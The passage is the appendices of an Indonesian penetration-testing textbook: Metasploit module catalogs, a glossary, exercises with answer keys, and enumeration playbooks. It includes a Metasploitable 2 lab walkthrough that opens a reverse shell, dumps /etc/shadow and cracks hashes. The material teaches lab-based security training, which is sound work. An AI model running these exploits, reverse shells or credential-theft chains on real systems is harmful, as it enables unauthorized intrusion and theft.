| 27017 |  TCP |  MongoDB |  Tanpa auth default historis |  
  
   
**Lampiran C: Katalog Modul Metasploit**  
Berikut modul-modul yang representatif dan sering dipakai, dikelompokkan per-  
kategori. Daftar ini tidak lengkap — Metasploit memiliki ribuan modul — tetapi  
mencakup yang paling berguna untuk pembelajaran di laboratorium.  
**C.1 Scanner Auxiliary**  
  
|  |  |  
| - | - |  
| **Modul** |  **Fungsi** |  
| auxiliary/scanner/portscan/tcp |  Pemindai port TCP |  
| auxiliary/scanner/smb/smb_version |  Versi SMB |  
| auxiliary/scanner/smb/smb_ms17_010 |  Deteksi EternalBlue |  
| auxiliary/scanner/smb/smb_enumshares |  Enumerasi share |  
| auxiliary/scanner/ssh/ssh_version |  Versi SSH |  
| auxiliary/scanner/ssh/ssh_login |  Brute-force SSH |  
| auxiliary/scanner/ftp/ftp_version |  Versi FTP |  
| auxiliary/scanner/ftp/anonymous |  Cek FTP anonim |  
| auxiliary/scanner/http/dir_scanner |  Enumerasi direktori web |  
| auxiliary/scanner/http/http_version |  Versi server web |  
| auxiliary/scanner/http/tomcat_mgr_login |  Brute Tomcat Manager |  
| auxiliary/scanner/mysql/mysql_login |  Brute MySQL |  
| auxiliary/scanner/mssql/mssql_login |  Brute MSSQL |  
| auxiliary/scanner/rdp/cve_2019_0708_bluekeep |  Deteksi BlueKeep |  
| auxiliary/scanner/snmp/snmp_enum |  Enumerasi SNMP |  
| auxiliary/scanner/vnc/vnc_none_auth |  VNC tanpa auth |  
  
   
**C.2 Exploit Terkenal (Lab)**  
  
|  |  |  
| - | - |  
| **Modul** |  **Target** |  
| exploit/unix/ftp/vsftpd_234_backdoor |  vsftpd 2.3.4 |  
| exploit/multi/samba/usermap_script |  Samba CVE-2007-2447 |  
| exploit/unix/irc/unreal_ircd_3281_backdoor |  UnrealIRCd |  
| exploit/unix/misc/distcc_exec |  distcc |  
| exploit/multi/misc/java_rmi_server |  Java RMI |  
| exploit/multi/http/tomcat_mgr_upload |  Tomcat Manager |  
| exploit/multi/http/php_cgi_arg_injection |  PHP CGI |  
| exploit/windows/smb/ms17_010_eternalblue |  EternalBlue |  
| exploit/windows/smb/psexec |  Eksekusi via kredensial SMB |  
| exploit/windows/rdp/cve_2019_0708_bluekeep_rce |  BlueKeep |  
| exploit/multi/http/apache_mod_cgi_bash_env_exec |  Shellshock |  
| exploit/multi/handler |  Pendengar payload universal |  
  
   
**C.3 Modul Post-Exploitation**  
  
|  |  |  
| - | - |  
| **Modul** |  **Fungsi** |  
| post/multi/recon/local_exploit_suggester |  Saran exploit eskalasi |  
| post/multi/manage/autoroute |  Pivoting |  
| post/multi/gather/env |  Variabel lingkungan |  
| post/windows/gather/hashdump |  Hash Windows |  
| post/windows/gather/enum_logged_on_users |  Pengguna aktif |  
| post/linux/gather/enum_system |  Info sistem Linux |  
| post/linux/gather/hashdump |  Hash Linux |  
| post/windows/manage/migrate |  Migrasi proses otomatis |  
  
   
**C.4 Payload Umum**  
  
|  |  |  
| - | - |  
| **Payload** |  **Konteks** |  
| windows/x64/meterpreter/reverse_tcp |  Windows 64-bit |  
| windows/meterpreter/reverse_tcp |  Windows 32-bit |  
| linux/x64/meterpreter/reverse_tcp |  Linux 64-bit |  
| php/meterpreter/reverse_tcp |  Aplikasi PHP |  
| java/meterpreter/reverse_tcp |  Aplikasi Java |  
| python/meterpreter/reverse_tcp |  Lingkungan Python |  
| cmd/unix/reverse |  Shell Unix sederhana |  
| windows/x64/meterpreter/bind_tcp |  Bind (target membuka port) |  
  
   
**Lampiran D: Glosarium**  
**APT (Advanced Persistent Threat)**  
Kelompok penyerang terorganisir dan gigih, sering disponsori negara.  
**ARP Spoofing**  
Serangan yang memalsukan pemetaan IP-MAC untuk menyadap lalu lintas lokal.  
**Auxiliary**  
Jenis modul Metasploit tanpa payload: pemindai, fuzzer, sniffer.  
**Backdoor**  
Mekanisme akses tersembunyi yang memintas autentikasi normal. **Bind Shell**  
Payload yang membuka port di target untuk dihubungi penyerang.  
**Black Box**  
Pengujian tanpa pengetahuan awal tentang target.  
**Brute-Force**  
Mencoba semua kemungkinan kredensial secara sistematis.  
**Buffer Overflow**  
Menulis data melebihi batas buffer, dapat membajak eksekusi.  
**CIA Triad**  
Confidentiality, Integrity, Availability — tiga pilar keamanan.  
**CVE**  
Common Vulnerabilities and Exposures; penomoran kerentanan publik.  
**CVSS**  
Sistem skor keparahan kerentanan (0–10).  
**Command Injection**  
Menyisipkan perintah sistem melalui input yang tidak disanitasi.  
**Defense in Depth**  
Strategi pertahanan berlapis.  
**Dictionary Attack**  
Serangan kata sandi memakai daftar kata umum.  
**EDR**  
Endpoint Detection and Response; pemantauan perilaku host.  
**Encoder**  
Modul yang mengubah bentuk payload untuk menghindari karakter buruk/deteksi.  
**Enumerasi**  
Pengumpulan informasi rinci tentang target (pengguna, share, layanan).  
**Exploit**  
Kode/teknik yang memanfaatkan kerentanan.  
**Grey Box**  
Pengujian dengan pengetahuan sebagian.  
**Hash**  
Fungsi satu arah yang merepresentasikan data (mis. kata sandi).  
**Hashdump**  
Pengambilan hash kata sandi dari sistem terkompromi.  
**IDS/IPS**  
Sistem deteksi/pencegahan intrusi.  
**Kerberoasting**  
Serangan AD: meminta tiket layanan lalu memecahkannya offline.  
**Lateral Movement**  
Berpindah dari satu sistem terkompromi ke sistem lain.  
**Least Privilege**  
Prinsip memberi hak seminimal yang diperlukan.  
**LHOST / LPORT**  
Alamat/port pendengar di sisi penguji.  
**Meterpreter**  
Payload canggih Metasploit yang berjalan di memori dengan fitur kaya.  
**MITM**  
Man-in-the-Middle; penyerang menyisip di antara dua pihak.  
**MITRE ATT&CK**  
Basis pengetahuan taktik dan teknik penyerang.  
**NSE**  
Nmap Scripting Engine; skrip Lua untuk memperluas Nmap.  
**OSINT**  
Open-Source Intelligence; pengumpulan info dari sumber publik.  
**Payload**  
Kode yang dijalankan di target setelah eksploitasi.  
**Pass-the-Hash**  
Autentikasi memakai hash tanpa mengetahui kata sandi.  
**Patch**  
Pembaruan yang memperbaiki kerentanan.  
**Pivoting**  
Menggunakan host terkompromi untuk menjangkau jaringan lain.  
**Post-Exploitation**  
Aktivitas setelah akses diperoleh.  
**Privilege Escalation**  
Menaikkan hak dari pengguna rendah ke admin/root.  
**PTES**  
Penetration Testing Execution Standard.  
**RCE**  
Remote Code Execution; eksekusi kode jarak jauh.  
**Reverse Shell**  
Payload yang membuat target menghubungi penguji.  
**RHOSTS / RPORT**  
Alamat/port target.  
**RoE**  
Rules of Engagement; aturan keterlibatan pengujian.  
**Shellshock**  
Kerentanan Bash (CVE-2014-6271).  
**SIEM**  
Security Information and Event Management.  
**SQL Injection**  
Menyisipkan SQL jahat melalui input aplikasi.  
**Staged Payload**  
Payload dua tahap (stager + stage).  
**SUID**  
Bit izin Linux yang menjalankan program dengan hak pemilik.  
**Vulnerability**  
Kelemahan yang dapat dimanfaatkan.  
**WAF**  
Web Application Firewall.  
**White Box**  
Pengujian dengan pengetahuan penuh.  
**White Hat**  
Penguji etis yang bekerja dengan izin.  
**Workspace**  
Ruang kerja Metasploit untuk memisahkan data proyek.  
**XSS**  
Cross-Site Scripting; eksekusi skrip di browser korban.  
**Zero Trust**  
Model keamanan yang tidak mempercayai apa pun secara default.  
**Lampiran E: Referensi CVE yang Dibahas**  
Daftar kerentanan yang menjadi studi kasus dalam buku ini, beserta ringkasannya  
untuk rujukan cepat.  
  
|  |  |  |  |  
| - | - | - | - |  
| **CVE** |  **Komponen** |  **Jenis** |  **Dampak** |  
| CVE-2011-2523 |  vsftpd 2.3.4 |  Backdoor |  Shell root |  
| CVE-2007-2447 |  Samba 3.0.x |  Command injection |  Shell root |  
| CVE-2010-2075 |  UnrealIRCd |  Backdoor |  Shell root |  
| CVE-2004-2687 |  distcc |  Misconfiguration/RCE |  Shell daemon |  
| CVE-2012-1823 |  PHP CGI |  Argument injection |  Shell www-data |  
| CVE-2017-0143..0148 |  SMBv1 (MS17-010) |  RCE |  SYSTEM, wormable |  
| CVE-2019-0708 |  RDP (BlueKeep) |  RCE |  SYSTEM, wormable |  
| CVE-2014-6271 |  Bash (Shellshock) |  Command injection |  RCE via CGI |  
  
   
**E.1 Kerentanan Historis Penting Lain (Pengetahuan Umum)**  
Selain yang dipraktikkan, beberapa kerentanan bersejarah layak dikenali karena  
dampaknya yang luas:  
  
|  |  |  |  
| - | - | - |  
| **Nama** |  **Komponen** |  **Catatan** |  
| Heartbleed (CVE-2014-0160) |  OpenSSL |  Kebocoran memori server, termasuk kunci privat |  
| Dirty COW (CVE-2016-5195) |  Kernel Linux |  Privilege escalation lokal |  
| Log4Shell (CVE-2021-44228) |  Apache Log4j |  RCE via logging, dampak global masif |  
| Spring4Shell (CVE-2022-22965) |  Spring Framework |  RCE pada aplikasi Java |  
| PrintNightmare (CVE-2021-34527) |  Windows Print Spooler |  RCE/privilege escalation |  
  
   
**Mengenali pola kerentanan historis membantu penguji dan pembela**  
mengantisipasi kelas masalah yang sama di perangkat lunak baru. Sejarah  
keamanan cenderung berulang dalam bentuk yang mirip.  
**Lampiran F: Bank Latihan dan Kunci Jawaban**  
Latihan berikut membantu menguji pemahaman. Kerjakan terlebih dahulu sebelum  
melihat kunci jawaban. Latihan praktik harus dilakukan hanya di laboratorium sendiri.  
**F.1 Bagian I — Fondasi**  
**1. Sebutkan tiga pilar CIA Triad dan jelaskan masing-masing secara singkat.** Confidentiality (kerahasiaan — hanya pihak berwenang dapat mengakses), Integrity (integritas — data tidak diubah tanpa izin), Availability (ketersediaan — layanan tersedia saat dibutuhkan). **2. Apa perbedaan utama antara vulnerability assessment dan penetration testing?** Vulnerability assessment hanya mengidentifikasi dan mendaftar kerentanan; penetration testing melangkah lebih jauh dengan benar-benar mengeksploitasinya untuk membuktikan dampak nyata. **3. Pada lapisan OSI manakah serangan ARP spoofing bekerja?** Lapisan 2 (Data Link). **4. Sebutkan urutan three-way handshake TCP.** SYN → SYN/ACK → ACK. **5. Port 445 umumnya digunakan oleh layanan apa, dan kerentanan terkenal apa yang menyasarnya?** SMB; kerentanan terkenal adalah EternalBlue (MS17-010). **6. Perintah apa yang digunakan untuk mencari berkas dengan bit SUID di Linux?**  
find / -perm -4000 -type f 2>/dev/null  
**7. Apa satu-satunya pembeda hukum dan antara penguji penetrasi**  
**dan penjahat siber?**  
Izin (authorization). Keterampilan teknisnya identik; yang membedakan adalah ada  
tidaknya izin.  
**8. Pasal UU ITE manakah yang relevan dengan penyadapan/intersepsi**  
**ilegal?**  
Pasal 31.  
**F.2 Bagian II — Metasploit dan Lab**  
  
|  |  
| - |  
| **9. Sebutkan tujuh jenis modul Metasploit.**  **exploit, payload, auxiliary, post, encoder, nop, evasion.** |  
| **10. Apa perbedaan antara payload staged dan stageless? Bagaimana**  **membedakannya dari namanya?** |  
| Staged  dikirim  dua  tahap  (stager  +  stage),  ditandai  "/"  (mis. |  
| meterpreter/reverse_tcp);  stageless  dikirim  sekaligus,  ditandai  "\_"  (mis.  meterpreter_reverse_tcp). |  
| **11. Mengapa reverse_tcp lebih sering dipilih daripada bind_tcp?** |  
| Karena firewall umumnya mengizinkan koneksi keluar tetapi memblokir koneksi  masuk; reverse_tcp membuat target menghubungi penguji sehingga menembus  NAT/firewall. |  
| **12.**  **Perintah**  **apa**  **yang**  **menguji**  **kerentanan**  **tanpa**  **benar-benar** |  
| **mengeksploitasi?**  check |  
| **13. Mengapa mode jaringan Bridged berbahaya untuk VM yang sengaja**  **rentan?** |  
| Karena menempatkan mesin rentan di jaringan nyata di mana mereka dapat |  
| diserang pihak luar; gunakan Host-Only atau Internal Network sebagai gantinya. |  
  
   
**14. Apa fungsi perintah setg ?**  
Menetapkan parameter secara global sehingga berlaku di semua modul tanpa perlu  
diketik ulang.  
**15. Mengapa Meterpreter lebih sulit dideteksi dibanding shell biasa?**  
Karena berjalan di memori (tanpa menulis ke disk), berkomunikasi terenkripsi, dan  
dapat bermigrasi antar-proses.  
**16. Apa tujuan database PostgreSQL dalam Metasploit?**  
Menyimpan host, layanan, kerentanan, kredensial, dan loot secara persisten antar-  
sesi, penting untuk proyek besar.  
**F.3 Bagian III — Eksploitasi**  
**17. Apa yang memicu backdoor vsftpd 2.3.4?**  
Nama pengguna yang mengandung urutan karakter ":)"; server lalu membuka shell di port 6200.  
**18. Mengapa eksploitasi Samba usermap_script memberikan hak root, sedangkan distcc hanya memberikan hak daemon?**  
Karena layanan Samba berjalan sebagai root sementara distcc berjalan sebagai pengguna daemon. Ini mengilustrasikan nilai prinsip least privilege. **19. Modul auxiliary apa yang dapat mendeteksi apakah host rentan terhadap MS17-010?**  
auxiliary/scanner/smb/smb_ms17_010 (atau skrip Nmap smb-vuln-ms17-010 ).  
**20. Apa pelajaran utama dari insiden WannaCry terkait EternalBlue?** Microsoft telah merilis tambalan dua bulan sebelumnya; organisasi yang menerapkan patch tepat waktu tidak terdampak. Manajemen patch adalah pertahanan terkuat.  
**21. Mengapa modul BlueKeep tergolong kurang stabil?** Karena pemilihan target yang salah (terkait konfigurasi memori) dapat menyebabkan target crash (BSOD) alih-alih memberikan sesi.  
**22. String payload klasik apa yang menandai serangan Shellshock?**  
() { :;};  yang disisipkan ke variabel lingkungan (sering melalui header  
HTTP).  
**23. Apa dua langkah serangan pada kasus Tomcat Manager?**  
Pertama, brute-force kredensial Manager yang lemah/default; kedua, deploy aplikasi  
WAR berbahaya untuk RCE.  
**F.4 Bagian IV — Teknik Lanjutan**  
**24. Jelaskan alur kombo "hashdump → John the Ripper".**  
Ambil hash dari target via hashdump, simpan ke berkas, lalu pecahkan dengan John  
memakai wordlist untuk memulihkan kata sandi.  
  
|  |  |  |  
| - | - | - |  
| **25. Apa fungsi Responder dalam serangan** |  **Active Directory di lab?** |    |  
| Menjawab palsu permintaan LLMNR/NBT-NS |  untuk menangkap hash |  autentikasi |  
| NTLMv2. |    |    |  
| **26.**  **Perintah**  **Meterpreter**  **apa**  **yang** |  **menyarankan**  **exploit** |    **privilege** |  
| **escalation lokal?** |    |    |  
  
   
run post/multi/recon/local_exploit_suggester  
**27. Apa yang dimaksud pivoting, dan perintah apa yang menambah rute ke jaringan internal?** Pivoting adalah menjangkau jaringan tersembunyi melalui host terkompromi; run autoroute -s  menambah rutenya. **28. Mengapa Bettercap bernilai edukatif meski mendemonstrasikan penyadapan?** Karena membuktikan secara konkret mengapa enkripsi menyeluruh dan proteksi layer-2 (DAI, 802.1X) wajib; setelah menyaksikan plaintext disadap, administrator tak akan membiarkan Telnet/FTP polos.  
**29. Sebutkan tiga kategori OWASP Top 10 beserta mitigasi intinya.**  
Injection (parameterized query), Broken Access Control (kontrol akses ketat),  
Cryptographic Failures (enkripsi kuat). (Jawaban dapat bervariasi.)  
**F.5 Bagian V — Pertahanan dan Pelaporan**  
**30. Sebutkan lima prinsip pertahanan terpenting dari buku ini.**  
Kurangi permukaan serang, patch dengan cepat, segmentasi, least privilege, pemantauan & respons.  
**31. Mengapa EDR dapat menangkap Meterpreter yang lolos dari antivirus tradisional?**  
Karena EDR memantau perilaku (injeksi proses, eksekusi dari memori, pemanggilan API mencurigakan), bukan hanya signature statis. **32. Sebutkan komponen utama laporan pentest standar.** Executive summary, ruang lingkup & metodologi, ringkasan temuan, temuan terperinci, rekomendasi, kesimpulan, lampiran. **33. Apa tanggung jawab etis terakhir setelah pengujian selesai?** Membersihkan semua jejak — payload, akun, tugas terjadwal, berkas yang ditanam — dan di lab mengembalikan VM ke snapshot bersih. **34. Mengapa setiap temuan dalam laporan harus disertai rekomendasi perbaikan?** Karena tujuan pengujian adalah memberdayakan organisasi memperkuat keamanannya, bukan sekadar menunjukkan kelemahan.  
**F.6 Latihan Praktik Laboratorium**  
**P1. Dari Kali, lakukan host discovery pada subnet lab Anda dan daftar semua host hidup.**  
Gunakan nmap -sn 192.168.56.0/24 atau modul auxiliary/scanner/portscan/tcp .  
**P2. Identifikasi versi seluruh layanan pada Metasploitable 2 dan catat minimal lima kerentanan potensial.**  
Gunakan db_nmap -sV , lalu cocokkan versi (mis. vsftpd 2.3.4, Samba 3.0.20, UnrealIRCd) dengan searchsploit/search.  
**P3. Eksploitasi vsftpd 2.3.4, peroleh shell, lalu buktikan Anda root dan tampilkan /etc/shadow.**  
Gunakan modul vsftpd_234_backdoor; setelah shell, jalankan id dan cat /etc/shadow . Kembalikan snapshot setelah selesai. **P4. Lakukan hashdump pada target Windows lab (setelah EternalBlue) dan pecahkan satu hash dengan John/Hashcat.**  
Di Meterpreter jalankan hashdump , simpan, lalu hashcat -m 1000 atau john --format=nt dengan rockyou.txt.  
**P5. Susun satu halaman laporan temuan untuk salah satu eksploitasi yang Anda lakukan, mengikuti format pada Bab 35.**  
Sertakan tingkat keparahan (CVSS), sistem terdampak, deskripsi, langkah  
reproduksi, dampak, dan rekomendasi.  
**Lampiran G: Playbook Enumerasi per-Layanan**  
Playbook ringkas yang dapat diikuti langkah demi langkah saat menghadapi setiap layanan di laboratorium. Setiap playbook mengikuti pola: identifikasi → enumerasi →  
uji kerentanan → eksploitasi (bila sah) → mitigasi.  
**G.1 FTP (21)**  
nmap -sV -p21 TARGET # Cek login anonim nmap --script ftp-anon -p21 TARGET msf6 > use auxiliary/scanner/ftp/ftp_version msf6 > use auxiliary/scanner/ftp/anonymous  
**Jika versi rentan (mis. vsftpd 2.3.4), eksploitasi modul terkait # Mitigasi: SFTP, patch, nonaktifkan anonim**  
**G.2 SSH (22)**  
nmap -sV -p22 TARGET msf6 > use auxiliary/scanner/ssh/ssh_version # Brute-force hanya di lab: msf6 > use auxiliary/scanner/ssh/ssh_login  
**Mitigasi: kunci publik, MFA, nonaktifkan login root, fail2ban**  
**G.3 SMTP (25)**  
nmap -sV -p25 TARGET msf6 > use auxiliary/scanner/smtp/smtp_enum msf6 > use auxiliary/scanner/smtp/smtp_version  
**Mitigasi: nonaktifkan VRFY/EXPN, cegah open relay**  
**G.4 DNS (53)**  
nmap -sV -p53 TARGET dig axfr @TARGET domain.lab      # uji zone transfer # Mitigasi: batasi zone transfer ke server sekunder saja  
**G.5 HTTP/HTTPS (80/443)**  
nmap -sV -p80,443 TARGET whatweb http://TARGET nikto -h http://TARGET gobuster dir -u http://TARGET -w common.txt # Uji kerentanan web via Burp/sqlmap sesuai temuan # Mitigasi: patch, WAF, konfigurasi aman, HTTPS  
**G.6 SMB (139/445)**  
nmap -sV -p139,445 TARGET msf6 > use auxiliary/scanner/smb/smb_version msf6 > use auxiliary/scanner/smb/smb_enumshares nmap --script smb-vuln-ms17-010 -p445 TARGET # Jika rentan MS17-010, eksploitasi di VM lab # Mitigasi: patch, nonaktifkan SMBv1, SMB signing  
**G.7 SNMP (161/UDP)**  
nmap -sU -sV -p161 TARGET msf6 > use auxiliary/scanner/snmp/snmp_enum snmpwalk -c public -v1 TARGET  
**Mitigasi: ganti community string default, SNMPv3**  
**G.8 MySQL (3306) / MSSQL (1433) / PostgreSQL (5432)**  
msf6 > use auxiliary/scanner/mysql/mysql_login msf6 > use auxiliary/scanner/mssql/mssql_login  
msf6 > use auxiliary/scanner/postgres/postgres_login  
**Mitigasi: kredensial kuat, bind localhost, batasi akses**  
**G.9 RDP (3389)**  
nmap -sV -p3389 TARGET msf6 > use auxiliary/scanner/rdp/cve_2019_0708_bluekeep # Mitigasi: NLA, patch, jangan ekspos ke internet, VPN  
**G.10 VNC (5900)**  
msf6 > use auxiliary/scanner/vnc/vnc_none_auth msf6 > use auxiliary/scanner/vnc/vnc_login  
**Mitigasi: sandi kuat, tunneling**  
**G.11 Daftar Periksa Umum per-Target**  
1. Pemindaian penuh: nmap -sV -p- -A TARGET .  
2. Catat setiap layanan + versi ke database.  
3. Untuk tiap layanan, jalankan playbook enumerasi di atas.  
4. Cocokkan versi dengan kerentanan (search/searchsploit).  
5. Validasi dengan check sebelum eksploitasi.  
6. Eksploitasi di lab, dokumentasikan.  
7. Pasca-eksploitasi, eskalasi bila perlu.  
8. Bersihkan & kembalikan snapshot.  
**Lampiran H: Skenario Lab Lengkap — Menguasai Metasploitable 2**  
Lampiran ini menyatukan seluruh pelajaran dalam satu latihan menyeluruh:  
mengompromikan Metasploitable 2 dari awal hingga akhir, di laboratorium Anda  
sendiri. Ikuti sebagai ujian praktik.  
**H.1 Persiapan**  
- **Pastikan Kali dan Metasploitable 2 di jaringan host-only**  
- **Catat IP target (mis. 192.168.56.101)**  
msfconsole msf6 > workspace -a metasploitable2 msf6 > db_status  
**H.2 Tahap Pemetaan**  
msf6 > db_nmap -sV -p- 192.168.56.101 msf6 > hosts msf6 > services  
Anda akan menemukan belasan layanan terbuka. Catat masing-masing versinya. Ini  
adalah peta jalan Anda.  
**H.3 Memilih Jalur Serangan**  
Metasploitable 2 menawarkan banyak jalan masuk. Latihan yang baik adalah  
mencoba beberapa:  
  
|  |  |  |  
| - | - | - |  
| **Layanan** |  **Modul** |  **Hasil** |  
| vsftpd 2.3.4 |  vsftpd_234_backdoor |  root |  
| Samba 3.0.20 |  usermap_script |  root |  
| UnrealIRCd |  unreal_ircd_3281_backdoor |  root |  
| distcc |  distcc_exec |  daemon |  
| Java RMI |  java_rmi_server |  sesi Java |  
| Tomcat |  tomcat_mgr_upload |  sesi Java |  
| ingreslock |  netcat ke 1524 |  root |  
  
   
**H.4 Eksekusi Satu Jalur (Contoh: Samba)**  
msf6 > use exploit/multi/samba/usermap_script msf6 > set RHOSTS 192.168.56.101 msf6 > set payload cmd/unix/reverse msf6 > set LHOST 192.168.56.1 msf6 > exploit # Shell root diperoleh id cat /etc/shadow  
**H.5 Pasca-Eksploitasi**  
**Kumpulkan hash untuk latihan cracking cat /etc/shadow > shadow.txt   (via download di lab) # Enumerasi sistem**  
uname -a cat /etc/passwd netstat -antp  
**H.6 Cracking Hash**  
unshadow passwd.txt shadow.txt > crack.txt john crack.txt --wordlist=/usr/share/wordlists/rockyou.txt john --show crack.txt  
**H.7 Dokumentasi**  
Susun laporan mengikuti format Bab 35 untuk setiap jalur yang Anda eksploitasi:  
tingkat keparahan, langkah reproduksi, dampak, dan rekomendasi. Inilah keluaran  
nyata seorang penguji.  
**H.8 Pembersihan**  
**Akhiri semua sesi msf6 > sessions -K**  
**Kembalikan Metasploitable 2 ke snapshot bersih di VirtualBox**  
Menyelesaikan skenario ini dengan beberapa jalur berbeda membuktikan  
penguasaan metodologi end-to-end: pemetaan, analisis, eksploitasi, pasca-  
eksploitasi, cracking, pelaporan, dan pembersihan.  
**Lampiran I: Ujian Akhir dan Soal Tambahan**  
Kumpulan soal untuk menguji pemahaman menyeluruh. Kerjakan tanpa melihat  
materi, lalu cocokkan dengan bab terkait.  
**I.1 Pilihan Konsep**  
**U1. Mengapa payload reverse lebih andal menembus firewall dibanding**  
**bind?**  
Firewall umumnya mengizinkan koneksi keluar namun memblokir masuk; reverse membuat target menghubungi penguji. **U2. Apa perbedaan auxiliary dan exploit?**  
Auxiliary tidak mengirim payload (pemindai/fuzzer/brute); exploit memanfaatkan kerentanan dan biasanya memerlukan payload. **U3. Sebutkan urutan tahap PTES.**  
Pre-engagement, Intelligence Gathering, Threat Modeling, Vulnerability Analysis, Exploitation, Post-Exploitation, Reporting. **U4. Apa fungsi encoder, dan mengapa kurang efektif terhadap EDR modern?** Mengubah bentuk payload (hindari bad char/signature); EDR modern mendeteksi perilaku/memori, bukan sekadar signature statis. **U5. Jelaskan konsep pivoting.**  
Menggunakan host terkompromi sebagai jembatan untuk menjangkau jaringan internal yang tak terlihat langsung. **U6. Apa itu CVSS dan rentang skor Critical?**  
Sistem skor keparahan kerentanan; Critical = 9.0–10.0.  
**U7. Mengapa /etc/shadow bernilai bagi penyerang?**  
Berisi hash kata sandi yang dapat dipecahkan offline untuk memperoleh kredensial.  
**U8. Apa pelajaran utama insiden WannaCry?**  
Patch MS17-010 sudah tersedia dua bulan sebelumnya; manajemen patch adalah  
pertahanan terkuat.  
**I.2 Studi Kasus**  
**U9. Anda menemukan port 6667 menjalankan UnrealIRCd. Apa langkah**  
**Anda di lab?**  
Search modul unreal, gunakan unreal_ircd_3281_backdoor dengan payload reverse, eksploitasi, peroleh shell; mitigasi: patch & verifikasi integritas paket.  
**U10. Target menjalankan Tomcat dengan kredensial default. Jelaskan serangan dua langkah.**  
(1) Brute-force/konfirmasi kredensial Manager; (2) deploy WAR berbahaya via tomcat_mgr_upload untuk RCE.  
**U11. Anda mendapat shell sebagai www-data. Bagaimana mencoba**  
**eskalasi?**  
Jalankan local_exploit_suggester; periksa sudo -l, SUID, cron, kernel; gunakan vektor yang ditemukan.  
**U12. Jelaskan rantai Responder → Hashcat → psexec.**  
Responder menangkap NTLMv2, Hashcat memecahkannya (-m 5600), kredensial dipakai pada psexec untuk gerak lateral.  
**I.3 Pertahanan**  
**U13. Sebutkan lima prinsip pertahanan utama.**  
Kurangi permukaan serang, patch cepat, segmentasi, least privilege, pemantauan & respons. **U14. Bagaimana mencegah serangan Responder di AD?** Nonaktifkan LLMNR dan NBT-NS, aktifkan SMB signing, gunakan kata sandi kuat. **U15. Mengapa Base64 bukan enkripsi?**  
Base64 hanya encoding tanpa kunci; siapa pun dapat mendekodenya. Tidak memberi kerahasiaan. **U16. Apa fungsi EDR yang tidak dimiliki antivirus tradisional?** Pemantauan perilaku (injeksi proses, eksekusi memori, API mencurigakan), bukan hanya signature statis.  
**I.4 dan Hukum**  
**U17. Apa tiga pondasi pengujian yang sah?**  
Izin tertulis, batasan ruang lingkup/waktu/metode, dan kerahasiaan.  
**U18. Pasal UU ITE apa yang relevan dengan akses ilegal dan penyadapan?**  
Pasal 30 (akses ilegal) dan Pasal 31 (intersepsi/penyadapan).  
**U19. Apa yang dimaksud responsible disclosure?**  
Memberi tahu vendor secara privat dan memberi waktu memperbaiki sebelum mengungkap ke publik.  
**U20. Apa tanggung jawab etis terakhir setelah pengujian?**  
Membersihkan seluruh jejak (payload, akun, berkas) dan mengembalikan sistem/lab ke kondisi bersih.  
**Lampiran J: Sumber Daya, Wordlist, dan Peta Belajar**  
**J.1 Wordlist Umum**  
  
|  |  |  
| - | - |  
| **Wordlist** |  **Kegunaan** |  
| rockyou.txt |  Kata sandi umum (cracking) |  
| SecLists |  Koleksi lengkap: sandi, direktori, username, payload |  
| dirb/common.txt |  Penemuan direktori web |  
| unix_users.txt |  Enumerasi pengguna Unix |  
  
   
**J.2 Platform Latihan Legal**  
  
|  |  |  
| - | - |  
| **Platform** |  **Fokus** |  
| TryHackMe |  Pemula hingga menengah, terstruktur |  
| Hack The Box |  Menengah hingga mahir |  
| PortSwigger Academy |  Keamanan web (gratis) |  
| VulnHub |  VM boot-to-root |  
| OverTheWire |  Wargames dasar Linux/jaringan |  
| OffSec Proving Grounds |  Latihan gaya OSCP |  
  
   
**J.3 Sertifikasi yang Diakui**  
  
|  |  |  
| - | - |  
| **Sertifikasi** |  **Tingkat** |  
| eJPT |  Pemula |  
| PNPT |  Menengah, praktis |  
| OSCP |  Menengah-lanjut, sangat dihormati |  
| CEH |  Pengetahuan luas |  
| GPEN / GXPN |  Lanjutan (SANS) |  
| OSEP / OSWE |  Spesialis lanjutan |  
  
   
**J.4 Bacaan dan Dokumentasi**  
docs.metasploit.com — dokumentasi Framework  
docs.rapid7.com/metasploit — dokumentasi Pro  
- Metasploit Unleashed (OffSec)  
- "Metasploit: The Penetration Tester's Guide"  
- "The Web Application Hacker's Handbook"  
- OWASP Testing Guide  
- PTES — pentest-standard.org  
MITRE ATT&CK — attack.mitre.org  
**J.5 Peta Belajar 6 Bulan (Saran)**  
  
|  |  |  
| - | - |  
| **Bulan** |  **Fokus** |  
| 1 |  Linux, jaringan, konsep keamanan (Bagian I) |  
| 2 |  Metasploit & lab; tuntaskan Metasploitable 2 |  
| 3 |  Keamanan web; DVWA & PortSwigger Academy |  
| 4 |  Active Directory & privilege escalation |  
| 5 |  TryHackMe/HTB; latihan menyeluruh |  
| 6 |  Persiapan sertifikasi (eJPT/PNPT); pelaporan |  
  
   
Selalu berlatih hanya di lingkungan yang sah. Pengetahuan ini adalah amanah —  
gunakan untuk melindungi.  
**Lampiran K: Tinjauan dan Pertanyaan Review per Bagian**  
**K.1 Review Bagian I — Fondasi**  
**Poin kunci:** CIA Triad, model OSI/TCP-IP, port umum, dasar Linux, konsep  
kerentanan/exploit/payload, dan kerangka hukum-etika.  
**Apa tiga pilar CIA?**  
Confidentiality, Integrity, Availability.  
**Di lapisan mana ARP spoofing bekerja?**  
Lapisan 2 (Data Link).  
**Apa pembeda hukum penguji dan penjahat?**  
Izin.  
**K.2 Review Bagian II — Metasploit dan Lab**  
**Poin kunci:** tujuh jenis modul, msfconsole, database/workspace, staged vs stageless,  
lab terisolasi, PTES, payload/msfvenom, Meterpreter.  
**Sebutkan tujuh jenis modul.**  
exploit, payload, auxiliary, post, encoder, nop, evasion.  
**Mengapa reverse_tcp lebih umum?**  
Menembus firewall keluar/NAT.  
**Mode jaringan apa yang aman untuk lab?**  
Host-Only atau Internal.  
**K.3 Review Bagian III — Eksploitasi**  
**Poin kunci:** recon, scanning (db_nmap), analisis kerentanan, pola enam langkah,  
studi kasus vsftpd/Samba/EternalBlue dan lainnya.  
**Apa yang memicu backdoor vsftpd 2.3.4?**  
Username mengandung ":)".  
**Pelajaran WannaCry?**  
Patch sudah ada; manajemen patch adalah pertahanan terkuat.  
**K.4 Review Bagian IV — Teknik Lanjutan**  
**Poin kunci:** kombinasi alat, Bettercap/MITM, cracking, OWASP Top 10, Active  
Directory, privilege escalation, pivoting, automation.  
**Jelaskan rantai Responder→Hashcat→psexec.**  
Tangkap NTLMv2, pecahkan, pakai kredensial untuk gerak lateral.  
**Apa itu pivoting?**  
Menjangkau jaringan tersembunyi via host terkompromi.  
